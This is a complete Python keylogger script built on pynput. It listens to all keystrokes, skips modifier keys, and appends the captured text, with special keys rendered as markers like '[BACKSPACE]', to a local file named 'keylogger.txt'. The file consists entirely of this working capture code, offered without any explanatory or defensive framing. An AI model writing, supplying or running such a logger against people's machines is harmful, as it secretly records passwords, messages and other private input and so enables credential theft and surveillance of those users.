from pynput import keyboard

IGNORAR = {
    keyboard.Key.shift,
    keyboard.Key.shift_r,
    keyboard.Key.shift_l,
    keyboard.Key.ctrl,
    keyboard.Key.ctrl_r,
    keyboard.Key.ctrl_l,
    keyboard.Key.alt,
    keyboard.Key.alt_r,
    keyboard.Key.alt_l,
    keyboard.Key.cmd,
    keyboard.Key.cmd_r,
    keyboard.Key.cmd_l,
    keyboard.Key.caps_lock,
}


def on_press(key):

    if key in IGNORAR:
        return

    try:
        print(key)

        with open("keylogger.txt", "a", encoding="utf-8") as file:
            file.write(key.char)

    except AttributeError:
        with open("keylogger.txt", "a", encoding="utf-8") as file:
            match key:
                case keyboard.Key.space:
                    file.write(" ")
                case keyboard.Key.enter:
                    file.write("\n")
                case keyboard.Key.backspace:
                    file.write("[BACKSPACE]")
                case keyboard.Key.tab:
                    file.write("\t")
                case keyboard.Key.esc:
                    file.write("[ESC]")
                case _:
                    file.write(f"[{key}] ")


with keyboard.Listener(on_press=on_press) as listener:
    listener.join()
